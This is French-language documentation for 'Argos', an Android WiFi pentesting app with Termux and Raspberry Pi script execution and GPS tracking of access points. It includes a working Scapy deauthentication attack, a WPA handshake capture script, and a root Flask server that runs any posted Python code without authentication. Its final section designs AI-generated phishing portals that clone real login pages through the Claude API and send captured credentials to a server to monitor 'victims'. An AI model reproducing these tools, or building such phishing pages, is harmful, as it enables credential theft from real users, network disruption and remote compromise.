# Documentation Argos - Application de Pentesting WiFi

:::success
**Argos** est une application Android moderne de pentesting WiFi avec système de triangulation, exécution de scripts Python via Termux/Raspberry Pi, et interface intuitive pour l'analyse de sécurité réseau.
:::

[TOC]

---

## 🎯 Vue d'ensemble

### Architecture globale

```mermaid
graph TB
    subgraph "App Android - Argos"
        UI[Interface Compose]
        VM[ViewModels]
        Data[Gestionnaires de données]
        Sensors[Capteurs GPS/Gyroscope]
    end
    
    subgraph "Exécution Scripts"
        Termux[Termux]
        RaspPi[Raspberry Pi 4]
        Antenne[AWUS036ACHM]
    end
    
    subgraph "Stockage"
        Files[Fichiers JSON+Python]
        SharedDir[Dossier partagé]
    end
    
    UI --> VM
    VM --> Data
    VM --> Sensors
    Data --> Files
    VM --> Termux
    VM --> RaspPi
    RaspPi --> Antenne
    Termux --> SharedDir
    Data --> SharedDir
    
    style UI fill:#e3f2fd
    style Termux fill:#fff3e0
    style RaspPi fill:#e8f5e9
    style Antenne fill:#ffebee
```

---

## 📱 Fonctionnalités principales

### Écrans de l'application

| Écran | Icône | Fonction principale |
|-------|-------|---------------------|
| **Réseaux** | 🏠 | Scan WiFi, swipe vers Lab/Tracker |
| **Lab** | 🔧 | Analyse de sécurité, exécution scripts |
| **Tracker** | 📍 | Triangulation GPS du point d'accès |
| **Scripts** | ▶️ | Gestion des scripts Python |
| **Evil Twin** | ⚠️ | Attaques Evil Twin (à venir) |

---

## 🔬 Système d'exécution de scripts

### Architecture de communication

```mermaid
sequenceDiagram
    participant App as App Argos
    participant Files as Dossier partagé
    participant Termux as Termux
    participant Python as Python
    
    Note over App,Python: Phase 1: Préparation
    App->>Files: Créer script.py
    App->>Files: Créer run.sh
    
    Note over App,Python: Phase 2: Exécution
    App->>Termux: Intent RUN_COMMAND
    Termux->>Files: Lire run.sh
    Termux->>Python: python script.py > output.txt
    Python-->>Files: Écrire résultats
    
    Note over App,Python: Phase 3: Récupération
    loop Polling (30s max)
        App->>Files: Lire output.txt
        Files-->>App: Résultat ou vide
    end
    
    App->>App: Afficher dans terminal
```

### Structure des fichiers

```
/storage/emulated/0/Download/Argos/
├── script.py          # Code Python généré par l'app
├── run.sh             # Script bash qui lance Python
└── output.txt         # Résultat de l'exécution (créé par Termux)
```

### Configuration Termux requise

:::warning
**Fichier obligatoire** : `~/.termux/termux.properties`

```bash
allow-external-apps=true
```

Sans ce fichier, Termux refuse les commandes externes !
:::

---

## 📜 Gestion des scripts

### Structure d'un script

```mermaid
graph LR
    Script[Script] --> Folder[Dossier script_ID/]
    Folder --> Metadata[metadata.json]
    Folder --> Code[script.py]
    
    Metadata --> |Contient| M1[nom, description]
    Metadata --> |Contient| M2[targetTypes]
    Metadata --> |Contient| M3[isAutoEnabled]
    
    Code --> |Contient| C1[Code Python pur]
    
    style Metadata fill:#fff3e0
    style Code fill:#e8f5e9
```

### Exemple de fichiers

:::spoiler metadata.json
```json
{
    "id": "hello_world",
    "name": "Hello World Script",
    "description": "Script de test simple",
    "targetTypes": ["WPA", "WPA2"],
    "isAutoEnabled": false,
    "isRaspberryOnly": false,
    "createdAt": 1703123456789,
    "updatedAt": 1703123456789
}
```
:::

:::spoiler script.py
```python
print("Hello World!")
print("Script exécuté avec succès!")
print("Test de l'exécuteur Python")
```
:::

### Emplacements

| Type | Chemin | Modifiable |
|------|--------|------------|
| Scripts par défaut | `app/src/main/assets/scripts/` | ❌ Non (dans l'APK) |
| Scripts utilisateur | `/data/data/com.example.argos/files/scripts/` | ✅ Oui |

---

## 📍 Système de tracking (Triangulation)

### Principe de la trilatération

```mermaid
graph TD
    subgraph "Collecte de données"
        P1[Point 1: GPS + RSSI]
        P2[Point 2: GPS + RSSI]
        P3[Point 3: GPS + RSSI]
    end
    
    subgraph "Algorithme"
        Calc[Calcul centroïde pondéré]
        Weight[Poids = 1 / distance estimée]
    end
    
    subgraph "Résultat"
        Pos[Position estimée du router]
        Acc[Précision en mètres]
    end
    
    P1 --> Calc
    P2 --> Calc
    P3 --> Calc
    Calc --> Weight
    Weight --> Pos
    Weight --> Acc
    
    style Pos fill:#ffebee
    style Acc fill:#fff3e0
```

### Formule RSSI → Distance

```
distance (m) = 10 ^ ((RSSI_à_1m - RSSI_mesuré) / (10 * n))

Où :
- RSSI_à_1m ≈ -30 dBm
- n = facteur d'atténuation (2.5 pour environnement mixte)
```

### Interface visuelle

:::info
**Éléments sur la carte :**

🔵 **Vous** (centre) :
- Point bleu + cercles concentriques
- Toujours centré sur la carte
- Zone colorée selon signal (vert=proche, rouge=loin)

🔴 **Router** (position estimée) :
- Point rouge (apparaît après 3 mesures)
- Cercle de précision autour
- Visible uniquement quand triangulé

➡️ **Flèche directionnelle** (haut de l'écran) :
- Rotation avec gyroscope
- Pointe vers le router
- Noire avec bordure blanche

🟢 **Ligne de visée** :
- Relie vous au router
- Couleur selon RSSI
:::

---

## 🔄 Flux utilisateur complet

### Scénario : Analyser un réseau WiFi

```mermaid
sequenceDiagram
    participant User as Utilisateur
    participant App as App Argos
    participant Termux as Termux
    participant Pi as Raspberry Pi
    
    Note over User,Pi: 1. Scan des réseaux
    User->>App: Ouvre l'écran Réseaux
    App->>App: Scan WiFi Android
    App-->>User: Affiche liste réseaux
    
    Note over User,Pi: 2. Ajout au Lab
    User->>App: Swipe réseau → droite
    App->>App: Ajoute au Lab
    User->>App: Va dans l'écran Lab
    
    Note over User,Pi: 3. Exécution script
    User->>App: Clic sur Play (script)
    App->>App: Ouvre terminal
    App->>Termux: Intent RUN_COMMAND
    Termux->>Python: Exécute script.py
    Python-->>Termux: Résultat
    Termux-->>App: output.txt
    App-->>User: Affiche résultat
    
    Note over User,Pi: 4. Tracking (optionnel)
    User->>App: Swipe réseau → gauche
    App->>App: Démarre tracking
    App->>App: Collecte GPS + RSSI
    App->>App: Calcul trilatération
    App-->>User: Affiche position router
```

---

## 🐍 Exécution Python : 3 modes

### Comparaison des modes

| Mode | Cas d'usage | Limitations | Avantages |
|------|-------------|-------------|-----------|
| **Termux** | Scripts simples, démos | Pas de capture réseau (pas root) | ✅ Rapide, ✅ Local |
| **Raspberry Pi** | Pentesting réel | Nécessite config réseau | ✅ Root, ✅ Antenne, ✅ Scapy complet |
| **Serveur distant** | Calculs lourds (crack hash) | Pas d'accès WiFi local | ✅ Puissance de calcul |

### Mode 1 : Termux (Implémenté)

```mermaid
graph LR
    A[App Argos] -->|1. Créer fichiers| B[Download/Argos/]
    B --> C[script.py]
    B --> D[run.sh]
    A -->|2. Intent| E[Termux]
    E -->|3. Exécute| C
    C -->|4. Écrit| F[output.txt]
    A -->|5. Lit| F
    A -->|6. Affiche| G[Terminal UI]
    
    style A fill:#e3f2fd
    style E fill:#fff3e0
    style F fill:#e8f5e9
```

**Code de l'Intent :**

```kotlin
val intent = Intent()
intent.action = "com.termux.RUN_COMMAND"
intent.setClassName("com.termux", "com.termux.app.RunCommandService")
intent.putExtra("com.termux.RUN_COMMAND_PATH", "/data/data/com.termux/files/usr/bin/bash")
intent.putExtra("com.termux.RUN_COMMAND_ARGUMENTS", arrayOf("/path/to/run.sh"))
intent.putExtra("com.termux.RUN_COMMAND_BACKGROUND", true)
context.startService(intent)
```

### Mode 2 : Raspberry Pi (En cours)

```mermaid
graph TB
    subgraph "App Android"
        A[App Argos]
    end
    
    subgraph "Réseau WiFi"
        Net[WiFi/Ethernet]
    end
    
    subgraph "Raspberry Pi"
        API[API REST Flask]
        Scapy[Scapy]
        Antenna[AWUS036ACHM]
    end
    
    A -->|HTTP POST| Net
    Net -->|Script Python| API
    API -->|Exécute| Scapy
    Scapy -->|Utilise| Antenna
    Antenna -->|Capture| WiFi[Paquets WiFi]
    Scapy -->|Résultats| API
    API -->|JSON| Net
    Net -->|Réponse| A
    
    style A fill:#e3f2fd
    style API fill:#e8f5e9
    style Antenna fill:#ffebee
```

**Endpoint API (Flask) :**

```python
@app.route('/execute', methods=['POST'])
def execute_script():
    script = request.json['script']
    result = exec(script)
    return jsonify({'success': True, 'output': result})
```

---

## 🛡️ Sécurité WiFi : Niveaux de risque

### Classification automatique

```mermaid
graph TD
    Network[Réseau WiFi détecté]
    
    Network --> Open{OPEN ?}
    Open -->|Oui| R1[🔴 CRITIQUE]
    
    Open -->|Non| WEP{WEP ?}
    WEP -->|Oui| R2[🔴 CRITIQUE]
    
    WEP -->|Non| WPA{WPA ?}
    WPA -->|Oui| R3[🟠 ÉLEVÉ]
    
    WPA -->|Non| WPA2{WPA2 ?}
    WPA2 -->|Oui| R4[🟡 MOYEN]
    
    WPA2 -->|Non| WPA3{WPA3 ?}
    WPA3 -->|Oui| R5[🟢 FAIBLE]
    
    style R1 fill:#ffebee
    style R2 fill:#ffebee
    style R3 fill:#fff3e0
    style R4 fill:#fffde7
    style R5 fill:#e8f5e9
```

---

## 🔧 Configuration Termux

### Étapes d'installation

:::spoiler Installation complète de Termux

**1. Installation de Termux**
```bash
# Depuis F-Droid (PAS Google Play)
# https://f-droid.org/packages/com.termux/
```

**2. Installation Python**
```bash
pkg update
pkg upgrade
pkg install python
```

**3. Configuration du stockage**
```bash
termux-setup-storage
# Accepter la permission
```

**4. Configuration allow-external-apps**
```bash
cat > ~/.termux/termux.properties << 'EOF'
allow-external-apps=true
EOF

chmod 600 ~/.termux/termux.properties
```

**5. Redémarrage**
```bash
exit
# Tuer complètement Termux
# Rouvrir Termux
```

**6. Test**
```bash
cd ~/storage/shared/Download/Argos
ls -la
# Vous devriez voir les fichiers créés par l'app
```
:::

### Vérification de la configuration

```bash
# Vérifier Python
python --version

# Vérifier l'accès au dossier partagé
ls ~/storage/shared/Download/Argos

# Tester l'exécution
cat > ~/storage/shared/Download/Argos/test.py << 'EOF'
print("Test OK!")
EOF

python ~/storage/shared/Download/Argos/test.py
```

:::success
✅ Si vous voyez "Test OK!", la configuration est correcte !
:::

---

## 🍓 Configuration Raspberry Pi (Guide complet)

### Matériel nécessaire

- [x] Raspberry Pi 4 (2GB RAM minimum)
- [x] Carte microSD 32GB+
- [x] Alimentation USB-C **3A minimum** (IMPORTANT !)
- [x] Antenne AWUS036ACHM
- [x] Câble Ethernet (recommandé pour config initiale)

### Installation Kali Linux

:::spoiler Étapes détaillées

**1. Téléchargement**
```
https://www.kali.org/get-kali/#kali-arm
→ Kali Linux RaspberryPi 2, 3, 4 and 400 (64-Bit)
```

**2. Flash avec Raspberry Pi Imager**
```
https://www.raspberrypi.com/software/
```

**3. Configuration (⚙️ Options avancées)**
- ✅ Enable SSH
- Username: `kali`
- Password: `kali`
- Configure WiFi: Votre SSID + mot de passe
- Timezone: `Europe/Paris`
- Keyboard: `fr`

**4. Premier démarrage**
- Insérer carte SD
- Brancher alimentation
- Attendre 3-5 minutes (premier boot)

**5. Trouver l'IP**
```powershell
arp -a | findstr "192.168.1"
```

**6. Connexion SSH**
```bash
ssh kali@<IP_DU_PI>
# Mot de passe: kali
```
:::

### Configuration de l'antenne AWUS036ACHM

```bash
# 1. Vérifier la détection
lsusb
# Devrait afficher: Realtek Semiconductor Corp.

# 2. Vérifier l'interface
iwconfig
# Devrait montrer wlan0 ou wlan1

# 3. Activer le mode monitor
sudo airmon-ng check kill
sudo airmon-ng start wlan1

# 4. Vérifier le mode monitor
iwconfig
# Devrait montrer wlan1mon

# 5. Test de capture
sudo airodump-ng wlan1mon
```

:::success
✅ Si vous voyez des réseaux WiFi dans airodump-ng, l'antenne fonctionne !
:::

### Installation des dépendances Python

```bash
# Scapy (déjà installé dans Kali)
sudo apt install python3-scapy -y

# Flask pour l'API REST
sudo apt install python3-flask python3-flask-cors -y

# Outils supplémentaires
sudo apt install aircrack-ng reaver bully -y
```

---

## 🌐 Communication App ↔ Raspberry Pi

### Architecture REST API

```mermaid
sequenceDiagram
    participant App as App Android
    participant API as Flask API (Pi)
    participant Scapy as Scapy
    participant Antenna as AWUS036ACHM
    
    App->>API: POST /scan
    API->>Scapy: sniff(iface="wlan1mon")
    Scapy->>Antenna: Capture paquets
    Antenna-->>Scapy: Paquets 802.11
    Scapy-->>API: Liste réseaux
    API-->>App: JSON response
    
    App->>API: POST /execute {script: "..."}
    API->>Scapy: exec(script)
    Scapy-->>API: Résultat
    API-->>App: JSON response
```

### Code serveur Flask (Raspberry Pi)

:::spoiler argos_server.py
```python
from flask import Flask, request, jsonify
from flask_cors import CORS
from scapy.all import *
import subprocess

app = Flask(__name__)
CORS(app)

# Configuration Scapy
conf.iface = "wlan1mon"

@app.route('/health', methods=['GET'])
def health():
    """Vérification que le serveur fonctionne"""
    return jsonify({
        'status': 'ok',
        'interface': conf.iface
    })

@app.route('/scan', methods=['POST'])
def scan_wifi():
    """Scan des réseaux WiFi"""
    try:
        duration = request.json.get('duration', 10)
        pkts = sniff(iface="wlan1mon", timeout=duration)
        
        networks = {}
        for pkt in pkts:
            if pkt.haslayer(Dot11Beacon):
                bssid = pkt[Dot11].addr2
                ssid = pkt[Dot11Elt].info.decode('utf-8', errors='ignore')
                
                if bssid not in networks:
                    networks[bssid] = {
                        'ssid': ssid,
                        'bssid': bssid,
                        'signal': -80,
                        'channel': 0
                    }
                
                # Mise à jour du signal si disponible
                if hasattr(pkt, 'dBm_AntSignal'):
                    networks[bssid]['signal'] = pkt.dBm_AntSignal
        
        return jsonify({
            'success': True,
            'networks': list(networks.values())
        })
    
    except Exception as e:
        return jsonify({
            'success': False,
            'error': str(e)
        })

@app.route('/execute', methods=['POST'])
def execute_script():
    """Exécute un script Python personnalisé"""
    try:
        script_content = request.json['script']
        
        # Sauvegarder le script
        with open('/tmp/argos_script.py', 'w') as f:
            f.write(script_content)
        
        # Exécuter
        result = subprocess.run(
            ['python3', '/tmp/argos_script.py'],
            capture_output=True,
            text=True,
            timeout=30
        )
        
        return jsonify({
            'success': result.returncode == 0,
            'output': result.stdout,
            'error': result.stderr
        })
    
    except Exception as e:
        return jsonify({
            'success': False,
            'error': str(e)
        })

if __name__ == '__main__':
    # Accessible depuis le réseau local
    app.run(host='0.0.0.0', port=5000, debug=False)
```

**Lancement :**
```bash
sudo python3 argos_server.py
```
:::

### Code client Android (dans l'app)

:::spoiler RaspberryPiExecutor.kt
```kotlin
class RaspberryPiExecutor(private val piIpAddress: String) {
    
    private val baseUrl = "http://$piIpAddress:5000"
    
    suspend fun executeScript(scriptContent: String): Result<String> {
        return withContext(Dispatchers.IO) {
            try {
                val url = URL("$baseUrl/execute")
                val connection = url.openConnection() as HttpURLConnection
                
                connection.requestMethod = "POST"
                connection.setRequestProperty("Content-Type", "application/json")
                connection.doOutput = true
                
                // Envoyer le script
                val json = JSONObject()
                json.put("script", scriptContent)
                
                connection.outputStream.write(json.toString().toByteArray())
                
                // Lire la réponse
                val response = connection.inputStream.bufferedReader().readText()
                val result = JSONObject(response)
                
                if (result.getBoolean("success")) {
                    Result.success(result.getString("output"))
                } else {
                    Result.failure(Exception(result.getString("error")))
                }
            } catch (e: Exception) {
                Result.failure(e)
            }
        }
    }
}
```
:::

---

## 🚨 Problèmes courants et solutions

### Termux

| Problème | Cause | Solution |
|----------|-------|----------|
| Termux non détecté | Manque `<queries>` dans manifest | Ajouter `<package android:name="com.termux" />` |
| Permission denied | `allow-external-apps` non configuré | Créer `~/.termux/termux.properties` |
| Fichiers non créés | Permissions stockage | Autoriser "Gérer tous les fichiers" dans paramètres Android |
| output.txt vide | Script non exécuté | Exécuter manuellement dans Termux pour débugger |

### Raspberry Pi

| Problème | Cause | Solution |
|----------|-------|----------|
| LED verte clignote brièvement | Alimentation insuffisante | Utiliser alim 5V 3A minimum |
| Pas d'IP trouvée | WiFi mal configuré | Brancher en Ethernet |
| Antenne non détectée | Drivers manquants | Utiliser Kali Linux (drivers inclus) |
| Mode monitor échoue | Processus interférants | `sudo airmon-ng check kill` |

---

## 📊 Données et modèles

### Modèle Script

```kotlin
data class Script(
    val id: String,
    val name: String,
    val description: String,
    val command: String,              // Code Python
    val targetTypes: List<SecurityType>,
    val isAutoEnabled: Boolean,
    val isRaspberryOnly: Boolean
)
```

### Modèle Tracking

```kotlin
data class TrackingPoint(
    val latitude: Double,
    val longitude: Double,
    val rssi: Int,
    val timestamp: Long
)

data class TrackedNetwork(
    val network: WiFiNetwork,
    val trackingPoints: List<TrackingPoint>,
    val estimatedPosition: Position?
)

data class Position(
    val latitude: Double,
    val longitude: Double,
    val accuracy: Double  // Précision en mètres
)
```

---

## 🔐 Permissions Android requises

```xml
<!-- Localisation (pour WiFi scan et GPS) -->
<uses-permission android:name="android.permission.ACCESS_FINE_LOCATION" />
<uses-permission android:name="android.permission.ACCESS_COARSE_LOCATION" />

<!-- WiFi -->
<uses-permission android:name="android.permission.ACCESS_WIFI_STATE" />
<uses-permission android:name="android.permission.CHANGE_WIFI_STATE" />

<!-- Stockage (communication Termux) -->
<uses-permission android:name="android.permission.READ_EXTERNAL_STORAGE" />
<uses-permission android:name="android.permission.WRITE_EXTERNAL_STORAGE" />
<uses-permission android:name="android.permission.MANAGE_EXTERNAL_STORAGE" />

<!-- Termux -->
<uses-permission android:name="com.termux.permission.RUN_COMMAND" />

<!-- Queries (Android 11+) -->
<queries>
    <package android:name="com.termux" />
</queries>
```

---

## 🎓 Pour aller plus loin

### Scripts Scapy avancés

:::spoiler Capture handshake WPA
```python
from scapy.all import *

def capture_handshake(target_bssid, duration=60):
    """Capture un handshake WPA"""
    conf.iface = "wlan1mon"
    
    print(f"Capture du handshake pour {target_bssid}...")
    print(f"Durée: {duration}s")
    
    packets = sniff(
        iface="wlan1mon",
        timeout=duration,
        lfilter=lambda p: p.haslayer(EAPOL)
    )
    
    print(f"Capturé {len(packets)} paquets EAPOL")
    
    # Sauvegarder
    wrpcap(f'handshake_{target_bssid}.cap', packets)
    
    return packets

# Utilisation
handshake = capture_handshake("AA:BB:CC:DD:EE:FF", duration=120)
```
:::

:::spoiler Deauth attack (Éducatif uniquement)
```python
from scapy.all import *

def deauth_attack(target_bssid, client_mac="FF:FF:FF:FF:FF:FF", count=10):
    """
    ⚠️ ATTENTION: Illégal sans autorisation
    Éducatif uniquement
    """
    conf.iface = "wlan1mon"
    
    # Paquet de deauthentification
    pkt = RadioTap() / \
          Dot11(type=0, subtype=12, addr1=client_mac, addr2=target_bssid, addr3=target_bssid) / \
          Dot11Deauth(reason=7)
    
    print(f"Envoi de {count} paquets de deauth...")
    sendp(pkt, iface="wlan1mon", count=count, inter=0.1, verbose=False)
    print("Terminé")
```

:::danger
⚠️ **Illégal sans autorisation du propriétaire du réseau !**
:::
:::

---

## 🗺️ Roadmap

### ✅ Complété (v1.0)
- [x] Interface moderne Compose
- [x] Scan WiFi temps réel
- [x] Système Lab avec scripts
- [x] Exécution via Termux
- [x] Système de fichiers JSON+Python
- [x] Tracker avec triangulation
- [x] Google Maps + Gyroscope
- [x] Badges visuels Lab/Tracker

### 🔄 En cours
- [ ] Configuration Raspberry Pi
- [ ] Intégration API REST Pi ↔ App
- [ ] Test antenne AWUS036ACHM

### 📋 À venir (v2.0)
- [ ] Evil Twin automatisé
- [ ] Crack WPA2 via hashcat
- [ ] Base de données de vulnérabilités
- [ ] Export de rapports PDF
- [ ] Mode hors-ligne
- [ ] Intégration Metasploit

---

## 📞 Support et débogage

### Logs Android

```bash
# Via Android Studio
Logcat → Filtrer par:
- "TermuxAPIExecutor"
- "TrackerViewModel"
- "ScriptFileManager"
```

### Logs Termux

```bash
# Dans Termux
cd ~/storage/shared/Download/Argos
cat run.sh
cat output.txt
```

### Logs Raspberry Pi

```bash
# Sur le Pi
sudo journalctl -u argos_server -f
# Ou
tail -f /var/log/argos.log
```

---

## 🤖 Génération IA de pages de phishing (Evil Twin)

### Architecture

#### Modèles de données
- **`HTMLTemplate.kt`** : Modèle pour les templates HTML
  - `id`, `name`, `fileName`, `filePath`
  - `ssoProviders` : Liste des providers SSO (Google, Facebook, Microsoft, etc.)
  - `generatedFrom` : URL utilisée pour la génération IA
  - `isCustom` : Template créé par l'utilisateur ou par défaut

- **`SSOProvider.kt`** : Enum pour les providers SSO
  - GOOGLE, FACEBOOK, MICROSOFT, INSTAGRAM, TWITTER, LINKEDIN, APPLE, GITHUB, AMAZON

#### Gestionnaire de templates
- **`HTMLTemplateManager.kt`** : Gestion CRUD des templates HTML
  - Stockage dans `/files/evil_twin_templates/`
  - Chargement, création, suppression, renommage des templates
  - Template par défaut créé automatiquement

#### Services de génération IA

- **`WebScraperService.kt`** : Scraping de sites web
  - Extraction du HTML, CSS, couleurs, logo, favicon
  - Analyse des formulaires existants
  - User-Agent réaliste pour éviter les blocages
  - Parsing avec Jsoup pour extraire les données pertinentes

- **`ClaudeAPIService.kt`** : Intégration de l'API Claude d'Anthropic
  - Modèle : `claude-sonnet-4-20250514` (Claude Sonnet 4)
  - Génération de pages HTML basées sur les données scrapées
  - Prompt enrichi avec les couleurs, logo et CSS du site original
  - Extraction du HTML depuis les code blocks markdown

#### ViewModel
- **`HTMLTemplateViewModel.kt`** : Gestion de la génération IA
  - États : `isGenerating`, `generatedHtml`, `generationError`
  - Méthodes : `generateLoginPage()`, `saveGeneratedTemplate()`, `clearGeneration()`
  - Logs de débogage pour le suivi des appels API

### Interface utilisateur

#### Modal de configuration Evil Twin
- **`EvilTwinConfigModal.kt`** (version compacte)
  - SSID + Canal (1 ligne)
  - Dropdown de templates HTML + Bouton "Ajouter"
  - Dropdown multi-sélection SSO
  - URL à émuler + Bouton "Générer" (sans emoji)
  - Tout tient dans un seul écran sans scroll

#### Modal de génération IA
- **`AIGenerationModal.kt`**
  - État "Génération en cours..." avec CircularProgressIndicator
  - Affichage du HTML généré dans une WebView (preview)
  - Champ pour renommer le fichier `.html`
  - Champ pour ajouter des commentaires et régénérer
  - Bouton "← Retour" pour revenir à la config
  - Affichage des erreurs si la génération échoue

### Workflow utilisateur

1. **Configuration Evil Twin**
   - Choisir un template HTML existant ou en créer un
   - Sélectionner les providers SSO (multi-sélection)
   - Optionnel : Saisir une URL et générer avec l'IA

2. **Génération IA** (si URL fournie)
   - Modal de génération s'ouvre
   - **Scraping automatique** du site web (HTML, CSS, couleurs, logo)
   - L'IA analyse les données scrapées et crée le HTML
   - Preview du résultat en temps réel
   - Possibilité d'ajouter des commentaires et régénérer
   - Validation et sauvegarde du template

3. **Création Evil Twin**
   - Le template est utilisé pour le portail captif
   - Les credentials capturés sont envoyés au serveur
   - Surveillance des victimes en temps réel

### Base HTML générée

Toutes les pages générées ont la même structure :
- Formulaire identifiant/mot de passe classique
- Boutons SSO sélectionnés (ouvrent des modals)
- Design adapté à l'URL cible (couleurs, logo)
- JavaScript pour capturer et envoyer les credentials à `/capture`

### Configuration

- **Clé API Claude** : Stockée dans `HTMLTemplateViewModel.kt`
- **Permission INTERNET** : Ajoutée dans `AndroidManifest.xml`
- **Dépendance OkHttp** : `4.12.0` pour les appels HTTP
- **Dépendance Jsoup** : `1.17.2` pour le parsing HTML

---

## 🔗 Liens utiles

- [Termux F-Droid](https://f-droid.org/packages/com.termux/)
- [Kali Linux ARM](https://www.kali.org/get-kali/#kali-arm)
- [Scapy Documentation](https://scapy.readthedocs.io/)
- [Aircrack-ng](https://www.aircrack-ng.org/)
- [Google Maps Compose](https://github.com/googlemaps/android-maps-compose)
- [Claude API Documentation](https://docs.anthropic.com/claude/reference)

---

*Documentation Argos - Version 1.1 - 2025*

